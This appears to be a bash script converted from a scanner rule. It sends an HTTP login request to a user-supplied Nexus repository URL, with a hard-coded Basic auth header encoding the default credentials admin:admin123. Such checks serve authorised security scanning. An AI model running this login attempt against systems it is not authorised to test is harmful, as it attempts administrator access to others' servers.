#!/bin/bash
# Converted from pocs\nexus-default-password.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/service/local/authentication/login" "Accept:application/json" "Authorization:Basic YWRtaW46YWRtaW4xMjM="
